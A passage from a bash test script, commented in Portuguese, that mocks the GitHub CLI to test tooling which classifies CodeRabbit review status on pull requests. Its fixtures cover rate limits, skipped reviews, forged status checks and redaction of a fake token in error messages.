      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"FAILURE","status":"COMPLETED","title":"fail","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"mallory-app"}}}]}}}}]}}}}}\n'
      ;;
    forged_newer_than_real)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"FAILURE","description":"Changes requested","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"coderabbitai"}},{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"ok","createdAt":"2026-09-03T10:10:00Z","creator":{"login":"mallory"}}]}}}}]}}}}}\n'
      ;;
    absent)
      printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"abcdef123456","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[]}}}}]}}}}}\n'
      ;;
    error|graphql_fail_check_success|graphql_fail_check_skipped)
      printf '{"errors":[{"message":"Service unavailable"}]}\n'
      exit 1
      ;;
    error_secret)
      printf '{"errors":[{"message":"%s ghp_%s"}]}\n' "$(printf 'x%.0s' {1..130})" "$(printf 'a%.0s' {1..36})"
      exit 1
      ;;
  esac
  exit 0
fi

if [ "${1:-}" = pr ] && [ "${2:-}" = checks ]; then
  case "$mode" in
    rate_limited_check)
      printf '[{"name":"CodeRabbit","state":"SUCCESS","description":"Review rate limited","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z"}]\n'
      ;;
    skipped_check|skipped_rollup|graphql_fail_check_skipped)
      printf '[{"name":"CodeRabbit","state":"SUCCESS","description":"Review skipped: bot user not eligible for review","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z"}]\n'
      ;;
    skipped_mid)
      printf '[{"name":"CodeRabbit","state":"SUCCESS","description":"Review completed; docs/ review skipped by path filter","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z"}]\n'
      ;;
    skipped_check_nl)
      # Linha em branco antes do status: a primeira linha não vazia é a que conta.
      printf '[{"name":"CodeRabbit","state":"SUCCESS","description":"\\n  \\r\\nReview skipped: bot user not eligible for review","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z"}]\n'
      ;;
    absent)
      printf '[]\n'
      ;;
    error|error_secret)
      printf 'internal error\n' >&2
      exit 1
      ;;
    *)
      printf '[{"name":"CodeRabbit","state":"SUCCESS","description":"ok","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z"}]\n'
      ;;
  esac
  exit 0
fi
exit 9
SH
chmod +x "$cr_bin/gh"

check_cr() {
  local mode="$1" expected="$2"
  (
    export PATH="$cr_bin:$PATH"
    export GH_MOCK_CR_MODE="$mode"
    . "$scripts_root/cr-status.sh"
    cr_status "acme" "groundfast" "10" "acme/groundfast"
    [ "$CR_CLASS" = "$expected" ] || fail "cr_status com mode=$mode esperado $expected, obteve $CR_CLASS (detail: $CR_DETAIL)"
    if [ "$mode" = rate_limited_rollup ]; then
      [ "$CR_BOT" = 'coderabbit: CodeRabbit SUCCESS — Review rate limited — quota exceeded' ] \
        || fail "cr_status rate limit com mensagem do bot incorreta: $CR_BOT"
      [ "$CR_DETAIL" = 'rate limited — o bot não revisou o head (rollup: CodeRabbit SUCCESS — Review rate limited — quota exceeded)' ] \
        || fail "cr_status rate limit com detalhe incorreto: $CR_DETAIL"
    fi
  )
}

check_cr "rate_limited_rollup" "rate_limited"
check_cr "rate_limited_summary_empty_title" "rate_limited"
check_cr "truncated_rollup" "error"
# O token de classe fica fora da linha do bot: só o nome, o estado e a description.
(
  export PATH="$cr_bin:$PATH" GH_MOCK_CR_MODE=rate_limited_rollup
  . "$scripts_root/cr-status.sh"
  cr_status "acme" "groundfast" "10" "acme/groundfast"
  [ "$CR_BOT" = "coderabbit: CodeRabbit SUCCESS — Review rate limited — quota exceeded" ] \
    || fail "CR_BOT do rollup rate limited trouxe o token de classe: $CR_BOT"
)
check_cr "success" "success"
check_cr "bot_suffix" "success"
# Review skipped (#166): state SUCCESS, mas o head não foi revisado.
check_cr "skipped_rollup" "skipped"
check_cr "skipped_rollup_nl" "skipped"
check_cr "skipped_mid" "success"
# Sem GraphQL autenticado, gh pr checks (sem ator/app) não pode forjar success nem skipped (T92).
check_cr "graphql_fail_check_success" "error"
check_cr "graphql_fail_check_skipped" "error"
# Anti-forja (T92): status/check com nome CodeRabbit de outro autor/app é ignorado em todas as classes.
check_cr "forged_status_success" "absent"
check_cr "forged_status_null_creator" "absent"
check_cr "forged_status_skipped" "absent"
check_cr "forged_status_rate_limited" "absent"
check_cr "forged_checkrun_success" "absent"
check_cr "forged_checkrun_pending" "absent"
check_cr "forged_checkrun_failure" "absent"
check_cr "forged_newer_than_real" "attention"
(
  export PATH="$cr_bin:$PATH" GH_MOCK_CR_MODE=skipped_rollup
  . "$scripts_root/cr-status.sh"
  cr_status "acme" "groundfast" "10" "acme/groundfast"
  [ "$CR_DETAIL" = 'review skipped — o bot pulou a review deste head (rollup: CodeRabbit SUCCESS — Review skipped: bot user not eligible for review)' ] \
    || fail "cr_status skipped com detalhe incorreto: $CR_DETAIL"
)
check_cr "pending" "pending"
check_cr "attention" "attention"
check_cr "absent" "absent"
check_cr "error" "error"
# Erro do graphql chega inteiro ao consumidor, que redige e só então corta:
# o token na coluna ~154 do erro era partido pelo corte antigo de 160.
(
  export PATH="$cr_bin:$PATH" GH_MOCK_CR_MODE=error_secret
  . "$scripts_root/cr-status.sh"
  cr_status "acme" "groundfast" "10" "acme/groundfast"
  printf '%s' "$CR_DETAIL" | REDACT_MAXCOL=4000 redact | grep -Fq 'ghp_[REDACTED]' \
    || fail "CR_DETAIL do erro graphql cortado antes da máscara: $(printf '%s' "$CR_DETAIL" | grep -o 'ghp_[a-z]*')"
  # O que o script sabe (leitura do rollup falhou) vem antes do texto de terceiro: o corte não o leva.
  printf '%s' "$CR_DETAIL" | redact | grep -Fq '(rollup error)' \
    || fail "CR_DETAIL do erro perdeu o estado do rollup no corte: $(printf '%s' "$CR_DETAIL" | redact | tail -c 40)"
)
# Pausado sai antes de qualquer leitura: o mock em modo error não chega a rodar.
(
  export PATH="$cr_bin:$PATH" GH_MOCK_CR_MODE=error GROUNDFAST_CODERABBIT=off
  . "$scripts_root/cr-status.sh"
  cr_status "acme" "groundfast" "10" "acme/groundfast"
  [ "$CR_CLASS" = "paused" ] || fail "cr_status com GROUNDFAST_CODERABBIT=off esperado paused, obteve $CR_CLASS"
)
# Default pausado: sem a variável e `off` pausam — só o valor exato `on` liga o bot.
for v in off ""; do
  rc=0; GROUNDFAST_CODERABBIT=$v bash -c '. "$1"; cr_paused' _ "$scripts_root/cr-status.sh" >/dev/null 2>&1 || rc=$?
  [ "$rc" -eq 0 ] || fail "cr_paused com GROUNDFAST_CODERABBIT='$v' deveria pausar (rc 0), rc=$rc"
done
rc=0; env -u GROUNDFAST_CODERABBIT bash -c '. "$1"; cr_paused' _ "$scripts_root/cr-status.sh" >/dev/null 2>&1 || rc=$?
[ "$rc" -eq 0 ] || fail "cr_paused sem a variável deveria pausar (rc 0), rc=$rc"
rc=0; GROUNDFAST_CODERABBIT=on bash -c '. "$1"; cr_paused' _ "$scripts_root/cr-status.sh" >/dev/null 2>&1 || rc=$?
[ "$rc" -eq 1 ] || fail "cr_paused com GROUNDFAST_CODERABBIT=on deveria ligar o bot (rc 1), rc=$rc"
# Valor não reconhecido avisa e segue pausado (fail-closed no default).
for v in ON true 1; do
  warn=$(GROUNDFAST_CODERABBIT=$v bash -c '. "$1"; cr_paused' _ "$scripts_root/cr-status.sh" 2>&1 >/dev/null; echo "rc=$?")
  printf '%s' "$warn" | grep -q 'rc=0' || fail "cr_paused com valor $v deveria retornar 0: $warn"
  printf '%s' "$warn" | grep -Fq 'não é reconhecido' || fail "cr_paused com valor $v não avisou: $warn"
done
# Sem a variável o cr_status sai paused sem ler o rollup (o mock em modo error não roda).
(
  export PATH="$cr_bin:$PATH" GH_MOCK_CR_MODE=error
  unset GROUNDFAST_CODERABBIT
  . "$scripts_root/cr-status.sh"
  cr_status "acme" "groundfast" "10" "acme/groundfast"
  [ "$CR_CLASS" = "paused" ] || fail "cr_status sem GROUNDFAST_CODERABBIT esperado paused, obteve $CR_CLASS"
)
echo "ok cr-status"

# 6. gh-thread.sh: ações sobre threads e chat CodeRabbit
thread_repo="$tmp/thread-repo"
mkdir -p "$thread_repo"
git -C "$thread_repo" init -q -b main
git -C "$thread_repo" remote add origin https://github.com/acme/demo.git

thread_bin="$tmp/thread-bin"
mkdir -p "$thread_bin"
cat >"$thread_bin/gh" <<'SH'
#!/usr/bin/env bash
set -euo pipefail
case "${1:-} ${2:-}" in
  'pr comment')
    [ "${GH_FAIL_POST:-0}" = 0 ] || { echo "post error" >&2; exit 1; }
    echo "https://github.com/acme/demo/pull/10#issuecomment-123"
    exit 0
    ;;
  'pr view')
    now_iso=$(jq -rn --argjson t "$(date -u +%s)" '$t | todateiso8601')
    past_iso=$(jq -rn --argjson t "$(( $(date -u +%s) - 300 ))" '$t | todateiso8601')
    case "${GH_MOCK_THREAD_CASE:-ok}" in
      already)
        printf '{"commits":[{"committedDate":"%s"}],"comments":[{"author":{"login":"tester"},"body":"@coderabbitai review","createdAt":"%s"}]}\n' "$past_iso" "$now_iso"
        ;;
      rate_limited)
        printf '{"commits":[{"committedDate":"%s"}],"comments":[{"author":{"login":"coderabbitai"},"body":"Action not completed\\nReview rate limited\\nYour next included review will be available in 15 minutes","createdAt":"%s"}]}\n' "$past_iso" "$now_iso"
        ;;
      performed)
        printf '{"commits":[{"committedDate":"%s"}],"comments":[{"author":{"login":"coderabbitai"},"body":"Action performed — review started","createdAt":"%s"}]}\n' "$past_iso" "$now_iso"
        ;;
      triggered)
        printf '{"commits":[{"committedDate":"%s"}],"comments":[{"author":{"login":"coderabbitai"},"body":"Review triggered","createdAt":"%s"}]}\n' "$past_iso" "$now_iso"
        ;;
      empty)
        printf '{"commits":[{"committedDate":"%s"}],"comments":[]}\n' "$past_iso"
        ;;
    esac
    exit 0
    ;;
  'api graphql')
    if [[ "$*" == *'--jq'* ]]; then
      exit 0
    fi
    printf '{"data":{"repository":{"pullRequest":{"timelineItems":{"nodes":[]}}}}}\n'
    exit 0
    ;;
esac
exit 9
SH
chmod +x "$thread_bin/gh"
cat >"$thread_bin/sleep" <<'SH'
#!/usr/bin/env bash
exit 0
SH
chmod +x "$thread_bin/sleep"

# Já postado após o head
(
  cd "$thread_repo"
  PATH="$thread_bin:$PATH" GH_MOCK_THREAD_CASE="already" \
    "$here/gh-thread.sh" cr acme/demo 10 review >"$tmp/thread-already.out" 2>&1
)
grep -Fq 'já postado após o head' "$tmp/thread-already.out" || fail "gh-thread não detectou comando já postado"

# Recusa por rate limit -> exit 5
set +e
(
  cd "$thread_repo"
  PATH="$thread_bin:$PATH" GH_MOCK_THREAD_CASE="rate_limited" GROUNDFAST_CR_ACK_WAIT=15 \
    "$here/gh-thread.sh" cr acme/demo 10 review >"$tmp/thread-rl.out" 2>&1
)
rl_rc=$?
set -e
[ "$rl_rc" -eq 5 ] || fail "gh-thread cr com recusa de rate limit deveria sair 5, saiu $rl_rc"
grep -Fq 'RATE LIMITED' "$tmp/thread-rl.out" || fail "gh-thread não explicou RATE LIMITED"

# #9: "Review triggered" é aceite (depois o bot pode editar para recusa).
set +e
(
  cd "$thread_repo"
  PATH="$thread_bin:$PATH" GH_MOCK_THREAD_CASE="triggered" GROUNDFAST_CR_ACK_WAIT=15 \
    "$here/gh-thread.sh" cr acme/demo 10 review >"$tmp/thread-triggered.out" 2>&1
)
trig_rc=$?
set -e
[ "$trig_rc" -eq 0 ] || fail "gh-thread cr com Review triggered deveria sair 0, saiu $trig_rc: $(cat "$tmp/thread-triggered.out")"
grep -Fq 'aceito' "$tmp/thread-triggered.out" || fail "gh-thread não aceitou Review triggered"
echo "ok gh-thread"

# 7. cycle.sh: orçamento, detecção de estagnação e cleanup
runtime="$tmp/cycle-runtime"
"$here/cycle.sh" end 99 acme/demo >/dev/null 2>&1 || true

set +e
XDG_RUNTIME_DIR="$runtime" "$here/cycle.sh" begin 99 acme/demo 0 >"$tmp/cycle-zero.out" 2>&1
zero_rc=$?
set -e
[ "$zero_rc" -eq 2 ] || fail "cycle.sh begin com orçamento 0 deveria sair 2, saiu $zero_rc"

# Abrir ciclo e testar estagnação e push
cycle_bin="$tmp/cycle-bin"
mkdir -p "$cycle_bin"
cat >"$cycle_bin/gh" <<'SH'
#!/usr/bin/env bash
set -euo pipefail
[ -z "${GH_MOCK_ARGV_LOG:-}" ] || printf '%s\n' "$*" >>"$GH_MOCK_ARGV_LOG"   # uma linha por chamada (#172)
# GH_MOCK_HEAD troca o head remoto do PR (teste 7, commit local sem push).
head_oid=${GH_MOCK_HEAD:-deadbeef12345678deadbeef12345678deadbeef}
if [ "${1:-}" = pr ] && [ "${2:-}" = comment ]; then
  # cov-comment.sh (teste 11): grava o corpo postado em GH_MOCK_LOG.
  [ "${GH_FAIL_POST:-0}" = 0 ] || { echo "post error" >&2; exit 1; }
  body=""
  while [ $# -gt 0 ]; do case "$1" in --body) body=${2:-}; shift ;; esac; shift; done
  printf '%s\n' "$body" >"${GH_MOCK_LOG:?}"
  echo "https://github.com/acme/demo/pull/99#issuecomment-777"
  exit 0
fi
if [ "${1:-}" = pr ] && [ "${2:-}" = view ]; then
  [ "${GH_MOCK_VIEW_FAIL:-0}" = 0 ] || { echo "HTTP 502: bad gateway" >&2; exit 1; }
  if [ -n "${GH_MOCK_COV_2ND:-}" ]; then  # cobertura aparece só da 2ª leitura em diante (teste 11)
    views=$(( $(cat "${GH_MOCK_LOG:?}.views" 2>/dev/null || echo 0) + 1 )); echo "$views" >"$GH_MOCK_LOG.views"
    [ "$views" -ge 2 ] && GH_MOCK_COV=$GH_MOCK_COV_2ND
  fi
  # Superconjunto do que cycle.sh e pr-goal.sh pedem. GH_MOCK_RD simula
  # CHANGES_REQUESTED do bot herdado (teste 9); GH_MOCK_COV=head|old|other
  # injeta um comentário de cobertura interna (teste 10).
  reviews='[]'; rd="${GH_MOCK_RD:-}"
  [ -n "$rd" ] && reviews='[{"author":{"login":"coderabbitai"},"state":"CHANGES_REQUESTED"}]'
  [ -n "${GH_MOCK_REVIEWS:-}" ] && reviews=$GH_MOCK_REVIEWS
  comments='[]'
  case "${GH_MOCK_COV:-}" in
    head)   comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"**Cobertura interna** · 2 passadas\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    old)    comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"<!-- groundfast-cobertura-interna: 0123456789abcdef0123456789abcdef01234567 -->","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    other)  comments='[{"author":{"login":"mallory"},"viewerDidAuthor":false,"includesCreatedEdit":false,"isMinimized":false,"body":"<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    edited) comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":true,"isMinimized":false,"body":"<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    quoted) comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"citando a thread:\n> <!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    fenced) comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"exemplo do formato:\n```\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->\n```","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    tilde)  comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"~~~text\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->\n~~~\nfim","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    mixed)  comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"```\n~~~\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->\n```","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    longer) comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"````\n```\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->\n````","createdAt":"2026-09-03T11:00:00Z"}]' ;;
    closed) comments='[{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"~~~\n```\n~~~\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->","createdAt":"2026-09-03T11:00:00Z"}]' ;;
  esac
  [ -n "${GH_MOCK_COMMENTS:-}" ] && comments=$GH_MOCK_COMMENTS
  printf '{"number":99,"mergeable":"MERGEABLE","state":"OPEN","commits":[{"oid":"%s"}],"headRefOid":"%s","baseRefName":"main","mergeStateStatus":"%s","reviewDecision":"%s","statusCheckRollup":%s,"comments":%s,"reviews":%s}\n' "$head_oid" "$head_oid" "${GH_MOCK_MSS:-CLEAN}" "$rd" "${GH_MOCK_ROLLUP:-[]}" "$comments" "$reviews"
  exit 0
fi
if [ "${1:-}" = api ] && [ "${2:-}" = graphql ]; then
  if [[ "$*" == *"reviewThreads"* ]]; then
    more=false; [ -n "${GH_MOCK_THREADS_MORE:-}" ] && more=true   # página seguinte sem fim
    [ -n "${GH_MOCK_THREADS_LOG:-}" ] && { a="$*"; printf '%s\n' "${a//$'\n'/ }" >>"$GH_MOCK_THREADS_LOG"; }   # uma linha por chamada
    printf '{"data":{"repository":{"pullRequest":{"reviewThreads":{"totalCount":1,"pageInfo":{"hasNextPage":%s,"endCursor":"c"},"nodes":%s}}}}}\n' "$more" "${GH_MOCK_THREADS:-[]}"
  elif [ "${GH_MOCK_CR:-}" = rate_limited ]; then
    printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"deadbeef12345678deadbeef12345678deadbeef","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"SUCCESS","status":"COMPLETED","title":"Review rate limited","description":"%s","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n' "${GH_MOCK_CR_DESC:-Review rate limited — quota exceeded}"
  elif [ "${GH_MOCK_CR:-}" = skipped ]; then
    printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"deadbeef12345678deadbeef12345678deadbeef","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"StatusContext","context":"CodeRabbit","state":"SUCCESS","description":"Review skipped: bot user not eligible for review","createdAt":"2026-09-03T10:05:00Z","creator":{"login":"coderabbitai"}}]}}}}]}}}}}\n'
  elif [ "${GH_MOCK_CR:-}" = success ]; then
    printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"deadbeef12345678deadbeef12345678deadbeef","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[{"__typename":"CheckRun","name":"CodeRabbit","conclusion":"SUCCESS","status":"COMPLETED","title":"Review completed","description":"ok","completedAt":"2026-09-03T10:05:00Z","startedAt":"2026-09-03T10:00:00Z","checkSuite":{"app":{"slug":"coderabbitai"}}}]}}}}]}}}}}\n'
  elif [[ "$*" == *"latestOpinionatedReviews"* ]]; then
    printf '{"data":{"repository":{"pullRequest":{"latestOpinionatedReviews":{"nodes":[]}}}}}\n'
  elif [[ "$*" == *"baseRepository"* ]]; then
    printf '{"data":{"repository":{"defaultBranchRef":{"name":"main"},"pullRequest":{"baseRefName":"main","baseRepository":{"object":null}}}}}\n'
  else
    printf '{"data":{"repository":{"pullRequest":{"commits":{"nodes":[{"commit":{"oid":"%s","committedDate":"2026-09-03T10:00:00Z","statusCheckRollup":{"contexts":{"nodes":[]}}}}]}}}}}\n' "$head_oid"
  fi
  exit 0
fi
if [ "${1:-}" = pr ] && [ "${2:-}" = checks ]; then
  [ "${GH_MOCK_NOCHECKS:-0}" = 0 ] || { echo "no checks reported on the 'x' branch" >&2; exit 1; }
  # --json devolve o bucket; o watch (sem --json) devolve o texto. Os dois
  # exits são independentes: o gh real sai 0 no --json mesmo com fail.
  if [[ " $* " == *" --json "* ]]; then
    if [ "${GH_MOCK_CHECKS_JSON_RC:-0}" != 0 ]; then
      echo "${GH_MOCK_CHECKS_JSON_ERR:-HTTP 502: bad gateway}" >&2
      exit "$GH_MOCK_CHECKS_JSON_RC"
    fi
    if [ -n "${GH_MOCK_CHECKS_JSON+x}" ]; then
      printf '%s\n' "$GH_MOCK_CHECKS_JSON"
    else
      printf '%s\n' '[{"name":"CI","bucket":"pass","state":"SUCCESS"}]'
    fi
    exit 0
  fi
  if [ -n "${GH_MOCK_CHECKS_TEXT+x}" ]; then
    printf '%s\n' "$GH_MOCK_CHECKS_TEXT"
  else
    printf 'CI\tpass\t1m0s\thttps://example.test/ci\t\n'
  fi
  exit "${GH_MOCK_CHECKS_RC:-0}"
fi
# .coderabbit.yaml da base: GH_MOCK_CFG=404 (ausente) ou o conteúdo em base64;
# GH_MOCK_CFG_YML vale para o .coderabbit.yml (padrão: o mesmo de GH_MOCK_CFG).
# Sem eles, o comportamento antigo abaixo (vazio com exit 0 = presente, sem flag).
if [ "${1:-}" = api ] && [[ "${2:-}" == repos/*/contents/* ]] && [ -n "${GH_MOCK_CFG:-}" ]; then
  cfg=$GH_MOCK_CFG; [[ "$2" == *.coderabbit.yml\?* ]] && cfg=${GH_MOCK_CFG_YML:-$cfg}
  [ "$cfg" = 404 ] && { echo "HTTP 404: Not Found" >&2; exit 1; }
  printf '%s\n' "$cfg"; exit 0
fi
# Checks obrigatórios da base (issue #112): GH_MOCK_REQ = contexts da branch
# protection (JSON); GH_MOCK_RULES = rules/branches (JSON) ou 403 (plano sem
# rulesets); GH_MOCK_REQ_FAIL=1 = leitura da branch falha.
if [ "${1:-}" = api ] && [ "${2:-}" = --paginate ] && [ "${3:-}" = --slurp ] && [[ "${4:-}" == repos/*/rules/branches/* ]]; then
  [ -z "${GH_MOCK_RULES_PAGES:-}" ] || { printf '%s\n' "$GH_MOCK_RULES_PAGES"; exit 0; }   # já é o array de páginas
  [ "${GH_MOCK_RULES:-}" = 502 ] && { echo "HTTP 502: bad gateway" >&2; exit 1; }
  [ "${GH_MOCK_RULES:-403}" = 403 ] && { echo "gh: Upgrade to GitHub Pro or make this repository public to enable this feature. (HTTP 403)" >&2; exit 1; }
  printf '[%s]\n' "$GH_MOCK_RULES"; exit 0   # --slurp: array de páginas
fi
if [ "${1:-}" = api ] && [[ "${2:-}" == repos/*/branches/* ]]; then
  [ "${GH_MOCK_REQ_FAIL:-0}" = 0 ] || { echo "HTTP 502: bad gateway" >&2; exit 1; }
  [ "${GH_MOCK_REQ:-}" = noprot ] && { printf '{"name":"main","protected":false}\n'; exit 0; }
  printf '{"name":"main","protected":false,"protection":{"required_status_checks":{"contexts":%s}}}\n' "${GH_MOCK_REQ:-[]}"; exit 0
fi
# Estrito (teste 9): leitura do .coderabbit.yaml da base falha sem 404 →
# cr_cfg=error quando não pausado; pausado não pode chegar aqui.
[ "${GH_MOCK_STRICT:-}" = 1 ] && { echo "contents: chamada inesperada ($*)" >&2; exit 9; }
exit 0
SH
chmod +x "$cycle_bin/gh"

# Comentário `@coderabbitai review` de $1 minutos atrás (idade em minutos inteiros, calculada na chamada).
ping_at() { jq -cn --arg t "$(jq -rn --argjson m "$1" 'now - $m * 60 | floor | todateiso8601')" '{author:{login:"tester"},body:"@coderabbitai review",createdAt:$t}'; }
cycle_repo="$tmp/cycle-repo"
mkdir -p "$cycle_repo"
git -C "$cycle_repo" init -q -b main
git -C "$cycle_repo" remote add origin https://github.com/acme/demo.git

(
  cd "$cycle_repo"
  export PATH="$cycle_bin:$PATH"
  export XDG_RUNTIME_DIR="$runtime"
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-1.out" || true
  grep -Fq 'início' "$tmp/cycle-1.out" || fail "ciclo 1 não foi marcado como início"

  # Marca push -> ciclo 2 deve ser 'mudou'
  "$here/cycle.sh" pushed 99 acme/demo >/dev/null
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-2.out" || true
  grep -Fq 'mudou' "$tmp/cycle-2.out" || fail "ciclo 2 após push não foi marcado como mudou"

  # Ciclo 3 sem push e mesmo fingerprint -> ESTAGNADO
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-3.out" || true
  grep -Fq 'ESTAGNADO' "$tmp/cycle-3.out" || fail "ciclo 3 sem push e mesmo fingerprint não estagnou"

  "$here/cycle.sh" end 99 acme/demo >/dev/null

  # owner/name é case-insensitive: o estado de `Acme/Demo` é o de `acme/demo`.
  "$here/cycle.sh" begin 7 Acme/Demo 60 >/dev/null || true
  "$here/cycle.sh" remaining 7 acme/demo >"$tmp/cycle-case.out" 2>&1 \
    || fail "remaining acme/demo não achou o estado aberto por Acme/Demo: $(cat "$tmp/cycle-case.out")"
  # O FS do macOS ignora caixa e acharia o estado mesmo sem minúscula: confira o nome.
  [ -f "$runtime/groundfast/groundfast-babysit-acme-demo-7.state" ] \
    || fail "estado de Acme/Demo não foi gravado com owner/name em minúsculas: $(ls "$runtime/groundfast")"
  ls "$runtime/groundfast" | grep -q 'Acme' && fail "nome do estado guardou a caixa original do repo"
  "$here/cycle.sh" end 7 acme/demo >/dev/null

  # Rate limit repetido conta ciclos antes de estagnar; com cobertura interna
  # (`+interno`) não há bot a esperar e o fingerprint igual estagna de imediato.
  export GH_MOCK_CR=rate_limited GH_MOCK_RD=CHANGES_REQUESTED
  "$here/cycle.sh" begin 99 acme/demo 60 >/dev/null || true
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-rl.out" || true
  grep -Fq 'aguardando (bot em rate limit' "$tmp/cycle-rl.out" || fail "rate limit repetido não ficou aguardando: $(grep '^CICLO' "$tmp/cycle-rl.out")"
  "$here/cycle.sh" end 99 acme/demo >/dev/null
  export GH_MOCK_COV=head
  "$here/cycle.sh" begin 99 acme/demo 60 >/dev/null || true
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-interno.out" || true
  grep -Fq 'cr=rate_limited+interno' "$tmp/cycle-interno.out" || fail "fingerprint do ciclo não trouxe +interno"
  grep -Fq 'ESTAGNADO' "$tmp/cycle-interno.out" || fail "com cobertura interna o ciclo repetido deveria estagnar: $(grep '^CICLO' "$tmp/cycle-interno.out")"
  "$here/cycle.sh" end 99 acme/demo >/dev/null
  unset GH_MOCK_CR GH_MOCK_RD GH_MOCK_COV

  # Gatilho 4 de coverage.md: base sem .coderabbit.yaml, ping de 14 min, zero atividade do bot.
  # O begin mede antes do --ping, então o ciclo 1 grava cr=absent e o critério 2 já traz a linha
  # `absent — bot chamado há 14 min, aguardando`. Sem cobertura o fingerprint igual estagna;
  # com a cobertura do head ele vira absent+interno e o begin seguinte lê `mudou`.
  export GH_MOCK_CFG=404 GH_MOCK_COMMENTS="[$(ping_at 14)]"
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-abs-1.out" || true
  grep -q '^FAIL  2 review absent — bot chamado há 14 min, aguardando' "$tmp/cycle-abs-1.out" \
    || fail "ciclo 1 não trouxe a linha do gatilho 4: $(grep ' 2 ' "$tmp/cycle-abs-1.out")"
  grep -Fq 'cr=absent|' "$tmp/cycle-abs-1.out" || fail "ciclo 1 com bot ausente não gravou cr=absent: $(grep '^fingerprint' "$tmp/cycle-abs-1.out")"
  "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-abs-2.out" || true
  grep -Fq 'ESTAGNADO' "$tmp/cycle-abs-2.out" || fail "bot ausente sem cobertura deveria estagnar: $(grep '^CICLO' "$tmp/cycle-abs-2.out")"
  "$here/cycle.sh" end 99 acme/demo >/dev/null
  cov_head='{"author":{"login":"tester"},"viewerDidAuthor":true,"includesCreatedEdit":false,"isMinimized":false,"body":"**Cobertura interna** · 2 passadas\n<!-- groundfast-cobertura-interna: deadbeef12345678deadbeef12345678deadbeef -->","createdAt":"2026-09-03T11:00:00Z"}'
  "$here/cycle.sh" begin 99 acme/demo 60 >/dev/null || true
  GH_MOCK_COMMENTS="[$(ping_at 14),$cov_head]" "$here/cycle.sh" begin 99 acme/demo 60 >"$tmp/cycle-abs-3.out" || true
  grep -Fq 'cr=absent+interno' "$tmp/cycle-abs-3.out" || fail "cobertura no bot ausente não trouxe +interno: $(grep '^fingerprint' "$tmp/cycle-abs-3.out")"
